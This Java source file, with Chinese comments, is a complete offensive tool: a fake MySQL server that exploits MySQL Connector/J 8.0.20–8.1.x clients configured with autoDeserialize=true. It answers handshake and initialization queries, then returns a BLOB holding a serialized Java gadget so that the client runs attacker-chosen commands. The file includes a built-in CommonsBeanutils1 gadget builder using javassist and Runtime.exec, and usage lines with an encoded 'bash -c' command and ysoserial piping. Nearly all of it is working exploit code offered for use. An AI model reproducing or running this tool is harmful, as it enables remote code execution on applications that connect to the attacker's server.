package com.mysql.fakeserver;

import java.io.*;
import java.math.BigInteger;
import java.net.*;
import java.util.Base64;
import java.util.Comparator;
import java.util.PriorityQueue;

/**
 * MySQL JDBC ORM 反序列化利用工具 — 恶意 MySQL 服务端 (CLI)
 *
 * @author unam4
 *
 * ═══════════════════════════════════════════════════════════════
 * 【工具定位】
 *   本工具专门针对 MySQL Connector/J 8.0.20 ~ 8.1.x 版本，利用 ORM 框架
 *   （MyBatis、Hibernate、Spring JDBC 等）执行查询时调用 rs.getObject()
 *   的特性，结合 autoDeserialize=true 配置触发 Java 反序列化漏洞实现 RCE。
 *
 *   注意：并非所有 ORM 都会无条件调用 rs.getObject()。实测结论：
 *   - Spring JdbcTemplate 的 queryForList()/queryForMap() 无条件调用 getObject()
 *   - MyBatis 默认（resultType=map、实体 Object 字段）把 BLOB 当 byte[] 走 getBytes()，
 *     仅单列 resultType="Object" 或显式注册 ObjectTypeHandler 时才调用 getObject()
 *   - Hibernate 默认走 getBytes()/getBlob()，不触发
 *
 *   与传统 FakeMySQLServer（依赖 interceptor 参数连接即触发）不同，本工具
 *   模拟完整的 MySQL 协议交互，在 ORM 业务查询阶段注入恶意 BLOB 数据，
 *   无需目标配置任何 interceptor 参数，仅需 autoDeserialize=true 即可利用。
 *
 *   ⚠ 8.0.20 以前的版本（8.0.19 及更早）请使用公开的 FakeMySQLServer 工具，
 *     通过 queryInterceptors / statementInterceptors 参数连接即触发。
 *
 * 【影响版本】
 *   MySQL Connector/J 8.0.20 ~ 8.1.x + ORM 框架
 *   （8.2+ 已移除 autoDeserialize 参数，无法利用）
 *
 * 【漏洞原理】
 *   MySQL Connector/J 在 autoDeserialize=true 时，对 BLOB 列调用
 *   rs.getObject() 会检测 0xACED 魔数并触发 ObjectInputStream.readObject()。
 *
 *   8.0.20 版本起，MySQL Connector/J 移除了对 ServerStatusDiffInterceptor
 *   的 getObject() 调用（修复了连接即触发的利用方式），但 ORM 框架在执行
 *   业务查询时仍会调用 rs.getObject()，因此可通过伪造 MySQL 服务端返回
 *   恶意 BLOB 数据来触发反序列化。
 *
 * 【与传统 FakeMySQLServer 的区别】
 *
 *   ┌──────────────────────┬─────────────────────────────────────────────────────────┐
 *   │ 对比项               │ 说明                                                    │
 *   ├──────────────────────┼─────────────────────────────────────────────────────────┤
 *   │ 传统 FakeMySQLServer │ 利用 interceptor 在连接阶段触发 SHOW SESSION STATUS     │
 *   │ (8.0.19 及以前)      │ 需要 URL 中配置 queryInterceptors/statementInterceptors │
 *   │                      │ 连接即触发，无需业务查询                                │
 *   ├──────────────────────┼─────────────────────────────────────────────────────────┤
 *   │ 本工具               │ 利用 ORM 框架业务查询阶段的 rs.getObject() 触发         │
 *   │ FakeMySQLORMServer   │ 仅需 autoDeserialize=true，无需 interceptor 参数        │
 *   │ (8.0.20 ~ 8.1.x)    │ 需要目标应用通过 ORM 执行 SELECT 查询                   │
 *   └──────────────────────┴─────────────────────────────────────────────────────────┘
 *
 * 【触发场景】
 *   任何使用 ORM/JDBC 框架执行查询并调用 rs.getObject() 的场景:
 *   - Spring JdbcTemplate: queryForList() / queryForMap()（唯一无条件触发）
 *   - MyBatis:          resultType="Object"（单列）或实体 Object 字段
 *                       + 显式注册 ObjectTypeHandler（默认 resultType=map 不触发）
 *   - 原生 JDBC:        ResultSet.getObject()
 *   - Hibernate/JPA:    默认走 getBytes()/getBlob()，不触发
 *
 *   注意：MyBatis/Hibernate 默认把 BLOB 列推断为 byte[] 走 getBytes()，
 *   绕过 autoDeserialize，需特定写法才触发。
 *
 * 【使用方法】
 *   方式1: 指定 base64 编码的序列化数据（完全可控）
 *     java -jar mysql-fake-orm-server.jar -b <base64_payload>
 *     java -jar mysql-fake-orm-server.jar -b <base64_payload> -p 3307
 *     # 配合 ysoserial 使用:
 *     java -jar ysoserial.jar CommonsCollections6 'touch /tmp/pwned' | base64 | tr -d '\n'
 *     # 然后将输出作为 -b 参数传入
 *
 *   方式2: 指定要执行的命令（内置 CB1 gadget 生成）
 *     java -jar mysql-fake-orm-server.jar -c "open /System/Applications/Calculator.app"
 *     java -jar mysql-fake-orm-server.jar -c "touch /tmp/pwned"
 *     java -jar mysql-fake-orm-server.jar -c "bash -c {echo,aWQ=}|{base64,-d}|bash"
 *
 *   注意: 必须指定 -b 或 -c 参数，否则打印帮助退出
 *
 *   可选参数:
 *     -p <port>  指定监听端口（默认 3307）
 *     -h         显示帮助
 *
 * 【JDBC URL 配置】
 *   jdbc:mysql://攻击机IP:<port>/test?autoDeserialize=true
 *
 *   仅需 autoDeserialize=true 参数，无需任何 interceptor 配置。
 *   目标应用通过 ORM 框架执行任意 SELECT 查询即可触发反序列化。
 *
 * 【漏洞调用链】
 *   ORM框架执行SQL查询（MyBatis/Hibernate/Spring JDBC）
 *   → ResultSet.getObject(columnIndex)
 *     → ResultSetImpl.getObject() [MySQL Connector/J 8.0.20~8.1.x]
 *       → 检测 BLOB 列 + autoDeserialize=true + 数据以 0xACED 开头
 *         → new ObjectInputStream(blobData).readObject()  ★ RCE
 *
 * ═══════════════════════════════════════════════════════════════
 */
public class FakeMySQLORMServer {

    static int FAKE_PORT = 3307;

    public static void main(String[] args) throws Exception {
        // ── 解析命令行参数 ──
        String base64Payload = null;
        String command = null;

        for (int i = 0; i < args.length; i++) {
            switch (args[i]) {
                case "-b":
                case "--base64":
                    if (i + 1 < args.length) base64Payload = args[++i];
                    break;
                case "-c":
                case "--cmd":
                    if (i + 1 < args.length) command = args[++i];
                    break;
                case "-p":
                case "--port":
                    if (i + 1 < args.length) FAKE_PORT = Integer.parseInt(args[++i]);
                    break;
                case "-h":
                case "--help":
                    printUsage();
                    return;
            }
        }

        System.out.println("═══════════════════════════════════════════════════════════");
        System.out.println(" FakeMySQLORMServer - MySQL ORM 反序列化利用工具");
        System.out.println(" @author unam4");
        System.out.println("─────────────────────────────────────────────────────────");
        System.out.println(" 影响: MySQL Connector/J 8.0.20 ~ 8.1.x + ORM 框架");
        System.out.println(" 原理: autoDeserialize=true + ORM 业务查询触发反序列化");
        System.out.println("═══════════════════════════════════════════════════════════");
        System.out.println();

        // ── Step 1: 加载 payload ──
        byte[] payload;

        if (base64Payload != null) {
            // 模式1: 从 base64 解码序列化数据（完全可控）
            try {
                base64Payload = base64Payload.replaceAll("\\s+", "");
                payload = Base64.getDecoder().decode(base64Payload);
            } catch (IllegalArgumentException e) {
                System.out.println("[-] base64 解码失败: " + e.getMessage());
                return;
            }
            System.out.println("[+] 从 base64 解码 payload 成功");
            System.out.println("[+] payload 大小: " + payload.length + " bytes");
            if (payload.length >= 2 && (payload[0] & 0xFF) == 0xAC && (payload[1] & 0xFF) == 0xED) {
                System.out.println("[+] 检测到 Java 序列化魔数 (0xACED) ✓");
            } else {
                System.out.println("[!] 警告: 数据不以 0xACED 开头，可能不是 Java 序列化数据");
                System.out.println("[!] 前4字节: " + bytesToHex(payload, 4));
            }
        } else if (command != null) {
            // 模式2: 根据命令生成 CB1 gadget
            System.out.println("[*] 执行命令: " + command);
            payload = buildCB1Payload(command);
            if (payload == null) {
                System.out.println("[-] payload 生成失败");
                return;
            }
            System.out.println("[+] CommonsBeanutils1 payload 生成成功 (" + payload.length + " bytes)");
        } else {
            // 未指定 payload 或命令，打印帮助并退出
            System.out.println("[-] 错误: 必须指定 -b <base64_payload> 或 -c <command> 参数");
            System.out.println();
            printUsage();
            return;
        }
        System.out.println();

        // ── Step 2: 启动恶意 MySQL 服务端 ──
        System.out.println("[*] 恶意 MySQL 服务端启动在端口 " + FAKE_PORT);
        System.out.println();
        System.out.println("═══════════════════════════════════════════════════════════");
        System.out.println("  目标 JDBC URL:");
        System.out.println("  jdbc:mysql://攻击机IP:" + FAKE_PORT + "/test?autoDeserialize=true");
        System.out.println();
        System.out.println("  目标应用通过 ORM 执行任意 SELECT 即可触发反序列化");
        System.out.println("═══════════════════════════════════════════════════════════");
        System.out.println();

        // 持续监听，支持多次连接
        try (ServerSocket ss = new ServerSocket(FAKE_PORT)) {
            while (true) {
                System.out.println("[*] 等待客户端连接...");
                Socket client = ss.accept();
                System.out.println("[+] 客户端已连接: " + client.getRemoteSocketAddress());

                final byte[] p = payload;
                new Thread(() -> {
                    try {
                        handleClient(client, p);
                    } catch (Exception e) {
                        System.out.println("[!] 处理客户端异常: " + e.getMessage());
                    }
                }).start();
            }
        }
    }

    // ═══════════════════════════════════════════════════════════════
    //  客户端处理
    // ═══════════════════════════════════════════════════════════════

    static void handleClient(Socket client, byte[] payload) throws Exception {
        try {
            InputStream in = client.getInputStream();
            OutputStream out = client.getOutputStream();

            // 1. 发送 Handshake 握手包
            writePacket(out, buildHandshake(), 0);

            // 2. 读取 HandshakeResponse（客户端认证）
            byte[] handshakeResp = readPacket(in);

            // 3. 返回 OK（认证成功）
            writePacket(out, okPacket(), 2);
            System.out.println("[+] 认证成功");

            // 4. 处理后续查询
            for (int round = 0; round < 100; round++) {
                byte[] pkt;
                try {
                    pkt = readPacket(in);
                } catch (IOException e) {
                    break;
                }
                if (pkt.length == 0) continue;

                int cmd = pkt[0] & 0xFF;
                if (cmd == 0x03) { // COM_QUERY
                    String sql = new String(pkt, 1, pkt.length - 1);
                    String sqlDisplay = sql.length() > 100 ? sql.substring(0, 100) + "..." : sql;
                    System.out.println("[>] COM_QUERY: " + sqlDisplay);

                    String sqlUpper = sql.toUpperCase().trim();
                    String sqlClean = sqlUpper.replaceAll("^/\\*.*?\\*/\\s*", "");

                    if (sqlClean.startsWith("SET ") || sqlClean.startsWith("KILL ")) {
                        writePacket(out, okPacket(), 1);
                    } else if (sql.contains("mysql-connector") || sqlClean.startsWith("SELECT @@SESSION.") || sqlClean.startsWith("SELECT @@") && sqlClean.contains(",")) {
                        // MySQL Connector/J 初始化查询 - 返回多列结果集
                        writeInitVarsResultSet(out, sql);
                    } else if (sqlClean.startsWith("SELECT @@")
                            || sqlClean.equals("SELECT 1")
                            || sqlClean.startsWith("SELECT 1 ")
                            || sqlClean.contains("INFORMATION_SCHEMA")
                            || sqlClean.startsWith("SHOW ")) {
                        String val = getInitQueryValue(sql);
                        writeSimpleResultSet(out, val);
                    } else {
                        // ★ 业务查询 → 注入序列化 payload
                        System.out.println("[★] 注入序列化 payload 到 BLOB 列！");
                        writeResultSetWithPayload(out, payload);
                        System.out.println("[★] payload 已发送，等待反序列化触发...");
                    }
                } else if (cmd == 0x01) { // COM_QUIT
                    System.out.println("[<] COM_QUIT");
                    break;
                } else if (cmd == 0x0E) { // COM_PING
                    writePacket(out, okPacket(), 1);
                } else {
                    writePacket(out, okPacket(), 1);
                }
            }
        } finally {
            client.close();
            System.out.println("[-] 客户端断开");
            System.out.println();
        }
    }

    // ═══════════════════════════════════════════════════════════════
    //  MySQL 协议实现
    // ═══════════════════════════════════════════════════════════════

    /**
     * 构建 MySQL 握手包
     * 模拟 MySQL 8.0.33 服务端，兼容 Connector/J 8.0.20 ~ 8.1.x
     */
    static byte[] buildHandshake() throws IOException {
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        buf.write(10); // protocol_version
        buf.write("8.0.33-fake-mysql-server\0".getBytes());
        writeInt4(buf, 1);  // connection_id
        buf.write(new byte[]{0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}); // auth_plugin_data_part_1
        buf.write(0x00); // filler
        writeInt2(buf, 0xF7FF); // capabilities_low
        buf.write(33);  // charset = utf8
        writeInt2(buf, 0x0002); // status_flags
        writeInt2(buf, 0x00FF); // capabilities_high
        buf.write(21); // auth_plugin_data_len
        buf.write(new byte[10]); // reserved
        buf.write(new byte[]{0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x0E, 0x0F, 0x10,
                0x11, 0x12, 0x13, 0x14, 0x00}); // auth_plugin_data_part_2
        buf.write("mysql_native_password\0".getBytes());
        return buf.toByteArray();
    }

    /**
     * 返回包含恶意 BLOB payload 的结果集
     * 当 autoDeserialize=true 且列类型为 BLOB 时，Connector/J 会对 0xACED 开头的数据
     * 调用 ObjectInputStream.readObject()
     */
    static void writeResultSetWithPayload(OutputStream out, byte[] payload) throws IOException {
        int seq = 1;
        // Column Count = 1
        writePacket(out, new byte[]{0x01}, seq++);
        // Column Def: BLOB 类型 (binary charset + BLOB type)
        writePacket(out, columnDefBlob("data"), seq++);
        // EOF
        writePacket(out, new byte[]{(byte) 0xFE, 0x00, 0x00, 0x02, 0x00}, seq++);
        // Row: 序列化 payload
        ByteArrayOutputStream row = new ByteArrayOutputStream();
        writeLenEncBytes(row, payload);
        writePacket(out, row.toByteArray(), seq++);
        // EOF
        writePacket(out, new byte[]{(byte) 0xFE, 0x00, 0x00, 0x02, 0x00}, seq++);
    }

    /**
     * BLOB 列定义 - 兼容 MySQL Connector/J 8.0.20 ~ 8.1.x
     * 关键: charset=binary(63) + type=BLOB(0xFC) + flags=BINARY|BLOB
     */
    static byte[] columnDefBlob(String name) throws IOException {
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        writeLenEncStr(buf, "def");       // catalog
        writeLenEncStr(buf, "test");      // schema
        writeLenEncStr(buf, "users");     // table (virtual)
        writeLenEncStr(buf, "users");     // org_table (physical)
        writeLenEncStr(buf, name);        // name (virtual)
        writeLenEncStr(buf, name);        // org_name (physical)
        buf.write(0x0C);                  // length of fixed-length fields
        writeInt2(buf, 63);               // character_set = binary (63)
        writeInt4(buf, 65535);            // column_length
        buf.write(0xFC);                  // column_type = MYSQL_TYPE_BLOB (252)
        writeInt2(buf, 0x0090);           // flags = BINARY(0x0080) + BLOB(0x0010)
        buf.write(0x00);                  // decimals
        writeInt2(buf, 0x0000);           // filler
        return buf.toByteArray();
    }

    /**
     * 处理 MySQL Connector/J 初始化查询 - 返回包含所有必要 server variables 的多列结果集
     *
     * 【兼容性关键】
     * MySQL Connector/J 8.0.20+ 在连接初始化时发送多列 SELECT 查询:
     *   SELECT @@session.auto_increment_increment, @@character_set_client, ...,
     *          @@time_zone, @@system_time_zone, ..., @@wait_timeout
     *
     * 必须正确返回 time_zone 和 system_time_zone，否则后续查询会因
     * NativeProtocol.configureTimezone() 中 serverTimeZone 为 null 导致 NPE。
     */
    static void writeInitVarsResultSet(OutputStream out, String sql) throws IOException {
        // 解析 SQL 中的列名
        String selectPart = sql;
        int selectIdx = selectPart.toUpperCase().indexOf("SELECT ");
        if (selectIdx >= 0) {
            selectPart = selectPart.substring(selectIdx + 7);
        }
        String[] columns = selectPart.split(",");
        int colCount = columns.length;

        String[] colNames = new String[colCount];
        String[] colValues = new String[colCount];
        for (int i = 0; i < colCount; i++) {
            String col = columns[i].trim();
            String alias;
            String varName;
            int asIdx = col.toUpperCase().lastIndexOf(" AS ");
            if (asIdx >= 0) {
                alias = col.substring(asIdx + 4).trim();
                varName = col.substring(0, asIdx).trim();
            } else {
                alias = col;
                varName = col;
            }
            colNames[i] = alias;
            colValues[i] = getVarValue(varName.toLowerCase());
        }

        int seq = 1;
        ByteArrayOutputStream countBuf = new ByteArrayOutputStream();
        writeLenEncInt(countBuf, colCount);
        writePacket(out, countBuf.toByteArray(), seq++);

        for (int i = 0; i < colCount; i++) {
            writePacket(out, columnDefVarchar(colNames[i]), seq++);
        }

        writePacket(out, new byte[]{(byte) 0xFE, 0x00, 0x00, 0x02, 0x00}, seq++);

        ByteArrayOutputStream row = new ByteArrayOutputStream();
        for (int i = 0; i < colCount; i++) {
            writeLenEncStr(row, colValues[i]);
        }
        writePacket(out, row.toByteArray(), seq++);

        writePacket(out, new byte[]{(byte) 0xFE, 0x00, 0x00, 0x02, 0x00}, seq++);
    }

    static String getVarValue(String varExpr) {
        if (varExpr.contains("auto_increment_increment")) return "1";
        if (varExpr.contains("character_set_client")) return "utf8mb4";
        if (varExpr.contains("character_set_connection")) return "utf8mb4";
        if (varExpr.contains("character_set_results")) return "utf8mb4";
        if (varExpr.contains("character_set_server")) return "utf8mb4";
        if (varExpr.contains("character_set_system")) return "utf8";
        if (varExpr.contains("collation_server")) return "utf8mb4_general_ci";
        if (varExpr.contains("collation_connection")) return "utf8mb4_general_ci";
        if (varExpr.contains("init_connect")) return "";
        if (varExpr.contains("interactive_timeout")) return "28800";
        if (varExpr.contains("license")) return "GPL";
        if (varExpr.contains("lower_case_table_names")) return "0";
        if (varExpr.contains("max_allowed_packet")) return "67108864";
        if (varExpr.contains("net_write_timeout")) return "60";
        if (varExpr.contains("performance_schema")) return "1";
        if (varExpr.contains("query_cache_size")) return "0";
        if (varExpr.contains("query_cache_type")) return "OFF";
        if (varExpr.contains("sql_mode")) return "STRICT_TRANS_TABLES";
        if (varExpr.contains("system_time_zone")) return "CST";
        if (varExpr.contains("time_zone")) return "SYSTEM";
        if (varExpr.contains("transaction_isolation")) return "REPEATABLE-READ";
        if (varExpr.contains("tx_isolation")) return "REPEATABLE-READ";
        if (varExpr.contains("transaction_read_only")) return "0";
        if (varExpr.contains("wait_timeout")) return "28800";
        if (varExpr.contains("have_query_cache")) return "NO";
        if (varExpr.contains("@@version")) return "8.0.33";
        return "0";
    }

    static String getInitQueryValue(String sql) {
        String sqlLower = sql.toLowerCase();
        if (sqlLower.contains("@@version")) return "8.0.33";
        if (sqlLower.contains("transaction_isolation")) return "REPEATABLE-READ";
        if (sqlLower.contains("transaction_read_only")) return "0";
        if (sqlLower.contains("autocommit")) return "1";
        if (sqlLower.contains("character_set")) return "utf8mb4";
        if (sqlLower.contains("collation")) return "utf8mb4_general_ci";
        if (sqlLower.contains("max_allowed_packet")) return "67108864";
        if (sqlLower.contains("wait_timeout")) return "28800";
        if (sqlLower.contains("select 1")) return "1";
        return "0";
    }

    static void writeSimpleResultSet(OutputStream out, String value) throws IOException {
        int seq = 1;
        writePacket(out, new byte[]{0x01}, seq++);
        writePacket(out, columnDefVarchar("val"), seq++);
        writePacket(out, new byte[]{(byte) 0xFE, 0x00, 0x00, 0x02, 0x00}, seq++);
        ByteArrayOutputStream row = new ByteArrayOutputStream();
        writeLenEncStr(row, value);
        writePacket(out, row.toByteArray(), seq++);
        writePacket(out, new byte[]{(byte) 0xFE, 0x00, 0x00, 0x02, 0x00}, seq++);
    }

    static byte[] columnDefVarchar(String name) throws IOException {
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        writeLenEncStr(buf, "def");
        writeLenEncStr(buf, "test");
        writeLenEncStr(buf, "t");
        writeLenEncStr(buf, "t");
        writeLenEncStr(buf, name);
        writeLenEncStr(buf, name);
        buf.write(0x0C);
        writeInt2(buf, 33);          // charset = utf8
        writeInt4(buf, 255);
        buf.write(0xFD);             // type = VARCHAR
        writeInt2(buf, 0x0000);
        buf.write(0x00);
        writeInt2(buf, 0x00);
        return buf.toByteArray();
    }

    // ═══════════════════════════════════════════════════════════════
    //  CommonsBeanutils1 Gadget 生成
    //  利用链: PriorityQueue → BeanComparator → TemplatesImpl.getOutputProperties()
    //         → newTransformer() → 加载恶意字节码 → 静态初始化块执行命令
    // ═══════════════════════════════════════════════════════════════

    @SuppressWarnings("unchecked")
    static byte[] buildCB1Payload(String command) {
        // 智能拆分命令: 检测操作系统决定 shell 包装
        String osName = System.getProperty("os.name").toLowerCase();
        String[] cmdArray;
        if (osName.contains("win")) {
            cmdArray = new String[]{"cmd.exe", "/c", command};
        } else {
            cmdArray = new String[]{"/bin/bash", "-c", command};
        }
        return buildCB1Payload(cmdArray);
    }

    @SuppressWarnings("unchecked")
    static byte[] buildCB1Payload(String... command) {
        try {
            Object templates = buildEvilTemplates(command);

            Class<?> bcClass = Class.forName("org.apache.commons.beanutils.BeanComparator");
            Comparator<Object> comparator =
                    (Comparator<Object>) bcClass
                            .getConstructor(String.class).newInstance("lowestSetBit");

            PriorityQueue<Object> queue = new PriorityQueue<>(2, comparator);
            queue.add(new BigInteger("1"));
            queue.add(new BigInteger("1"));

            java.lang.reflect.Field queueField =
                    PriorityQueue.class.getDeclaredField("queue");
            queueField.setAccessible(true);
            Object[] arr = (Object[]) queueField.get(queue);
            arr[0] = templates;
            arr[1] = templates;

            java.lang.reflect.Field propField = bcClass.getDeclaredField("property");
            propField.setAccessible(true);
            propField.set(comparator, "outputProperties");

            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            new ObjectOutputStream(bos).writeObject(queue);
            return bos.toByteArray();
        } catch (Exception e) {
            System.out.println("[-] gadget 构造失败: " + e);
            System.out.println("[-] 请确保 classpath 中包含 commons-beanutils 和 javassist");
            e.printStackTrace();
            return null;
        }
    }

    static Object buildEvilTemplates(String[] command) throws Exception {
        Class<?> poolCls = Class.forName("javassist.ClassPool");
        Object pool = poolCls.getMethod("getDefault").invoke(null);

        String className = "EvilTranslet_" + System.nanoTime();
        Object ctClass = poolCls.getMethod("makeClass", String.class).invoke(pool, className);

        Class<?> ctCls = Class.forName("javassist.CtClass");
        Object superCls = poolCls.getMethod("get", String.class)
                .invoke(pool, "com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
        ctCls.getMethod("setSuperclass", ctCls).invoke(ctClass, superCls);

        // 构建命令数组字符串
        StringBuilder cmdArray = new StringBuilder("new String[]{");
        for (int i = 0; i < command.length; i++) {
            if (i > 0) cmdArray.append(", ");
            cmdArray.append("\"").append(command[i].replace("\\", "\\\\").replace("\"", "\\\"")).append("\"");
        }
        cmdArray.append("}");

        // 添加静态初始化块执行命令
        Class<?> ctConCls = Class.forName("javassist.CtConstructor");
        Object clinit = ctCls.getMethod("makeClassInitializer").invoke(ctClass);
        ctConCls.getMethod("setBody", String.class)
                .invoke(clinit, "{ Runtime.getRuntime().exec(" + cmdArray.toString() + "); }");

        // 添加默认构造函数
        Class<?> ctNewConCls = Class.forName("javassist.CtNewConstructor");
        Object defCtor = ctNewConCls.getMethod("defaultConstructor", ctCls).invoke(null, ctClass);
        ctCls.getMethod("addConstructor", ctConCls).invoke(ctClass, defCtor);

        // 添加 AbstractTranslet 要求的 transform 方法
        Class<?> ctNewMCls = Class.forName("javassist.CtNewMethod");
        Class<?> ctMCls = Class.forName("javassist.CtMethod");

        Object m1 = ctNewMCls.getMethod("make", String.class, ctCls).invoke(null,
                "public void transform(com.sun.org.apache.xalan.internal.xsltc.DOM d, "
                        + "com.sun.org.apache.xml.internal.serializer.SerializationHandler[] h) "
                        + "throws com.sun.org.apache.xalan.internal.xsltc.TransletException {}", ctClass);
        ctCls.getMethod("addMethod", ctMCls).invoke(ctClass, m1);

        Object m2 = ctNewMCls.getMethod("make", String.class, ctCls).invoke(null,
                "public void transform(com.sun.org.apache.xalan.internal.xsltc.DOM d, "
                        + "com.sun.org.apache.xml.internal.dtm.DTMAxisIterator i, "
                        + "com.sun.org.apache.xml.internal.serializer.SerializationHandler h) "
                        + "throws com.sun.org.apache.xalan.internal.xsltc.TransletException {}", ctClass);
        ctCls.getMethod("addMethod", ctMCls).invoke(ctClass, m2);

        byte[] bytecode = (byte[]) ctCls.getMethod("toBytecode").invoke(ctClass);

        // 构造 TemplatesImpl 对象
        Class<?> tplCls = Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl");
        Object tpl = tplCls.newInstance();
        setField(tpl, "_bytecodes", new byte[][]{bytecode});
        setField(tpl, "_name", "MySQLExploit");
        setField(tpl, "_tfactory",
                Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl").newInstance());
        return tpl;
    }

    // ═══════════════════════════════════════════════════════════════
    //  工具方法
    // ═══════════════════════════════════════════════════════════════

    static String bytesToHex(byte[] data, int maxLen) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < Math.min(data.length, maxLen); i++) {
            sb.append(String.format("%02X ", data[i] & 0xFF));
        }
        return sb.toString().trim();
    }

    static void printUsage() {
        System.out.println("═══════════════════════════════════════════════════════════");
        System.out.println(" FakeMySQLORMServer - MySQL ORM 反序列化利用工具");
        System.out.println(" @author unam4");
        System.out.println("═══════════════════════════════════════════════════════════");
        System.out.println();
        System.out.println("漏洞影响:");
        System.out.println("  MySQL Connector/J 8.0.20 ~ 8.1.x + ORM 框架");
        System.out.println("  通过 autoDeserialize=true + ORM 业务查询触发反序列化 RCE");
        System.out.println("  (8.2+ 已移除 autoDeserialize，无法利用)");
        System.out.println();
        System.out.println("用法:");
        System.out.println("  java -jar mysql-fake-orm-server.jar [选项]");
        System.out.println();
        System.out.println("选项:");
        System.out.println("  -b, --base64 <data>  指定 base64 编码的序列化 payload");
        System.out.println("  -c, --cmd <command>  指定要执行的命令（内置 CB1 gadget）");
        System.out.println("  -p, --port <port>    监听端口（默认 3307）");
        System.out.println("  -h, --help           显示帮助");
        System.out.println();
        System.out.println("示例:");
        System.out.println("  java -jar mysql-fake-orm-server.jar -c \"touch /tmp/pwned\"");
        System.out.println("  java -jar mysql-fake-orm-server.jar -c \"id\" -p 13307");
        System.out.println("  java -jar mysql-fake-orm-server.jar -b rO0ABX...");
        System.out.println();
        System.out.println("目标 JDBC URL:");
        System.out.println("  jdbc:mysql://攻击机IP:3307/test?autoDeserialize=true");
        System.out.println();
        System.out.println("  仅需 autoDeserialize=true，目标 ORM 执行任意 SELECT 即触发。");
    }

    // ═══════════════════════════════════════════════════════════════
    //  MySQL 协议工具方法
    // ═══════════════════════════════════════════════════════════════

    static byte[] okPacket() {
        return new byte[]{0x00, 0x00, 0x00, 0x02, 0x00, 0x00, 0x00};
    }

    static void writePacket(OutputStream out, byte[] data, int seqId) throws IOException {
        int len = data.length;
        out.write(len & 0xFF);
        out.write((len >> 8) & 0xFF);
        out.write((len >> 16) & 0xFF);
        out.write(seqId & 0xFF);
        out.write(data);
        out.flush();
    }

    static byte[] readPacket(InputStream in) throws IOException {
        int b0 = in.read(), b1 = in.read(), b2 = in.read(), seq = in.read();
        if (b0 == -1) throw new IOException("EOF");
        int len = b0 | (b1 << 8) | (b2 << 16);
        byte[] data = new byte[len];
        int off = 0;
        while (off < len) {
            int n = in.read(data, off, len - off);
            if (n == -1) throw new IOException("EOF during payload");
            off += n;
        }
        return data;
    }

    static void writeLenEncStr(ByteArrayOutputStream buf, String s) throws IOException {
        byte[] b = s.getBytes("UTF-8");
        writeLenEncInt(buf, b.length);
        buf.write(b);
    }

    static void writeLenEncBytes(ByteArrayOutputStream buf, byte[] data) throws IOException {
        writeLenEncInt(buf, data.length);
        buf.write(data);
    }

    static void writeLenEncInt(ByteArrayOutputStream buf, int val) {
        if (val < 251) {
            buf.write(val);
        } else if (val < 0x10000) {
            buf.write(0xFC);
            buf.write(val & 0xFF);
            buf.write((val >> 8) & 0xFF);
        } else {
            buf.write(0xFD);
            buf.write(val & 0xFF);
            buf.write((val >> 8) & 0xFF);
            buf.write((val >> 16) & 0xFF);
        }
    }

    static void writeInt2(ByteArrayOutputStream buf, int val) {
        buf.write(val & 0xFF);
        buf.write((val >> 8) & 0xFF);
    }

    static void writeInt4(ByteArrayOutputStream buf, int val) {
        buf.write(val & 0xFF);
        buf.write((val >> 8) & 0xFF);
        buf.write((val >> 16) & 0xFF);
        buf.write((val >> 24) & 0xFF);
    }

    static void setField(Object obj, String name, Object value) throws Exception {
        Class<?> c = obj.getClass();
        while (c != null) {
            try {
                java.lang.reflect.Field f = c.getDeclaredField(name);
                f.setAccessible(true);
                f.set(obj, value);
                return;
            } catch (NoSuchFieldException e) {
                c = c.getSuperclass();
            }
        }
    }
}
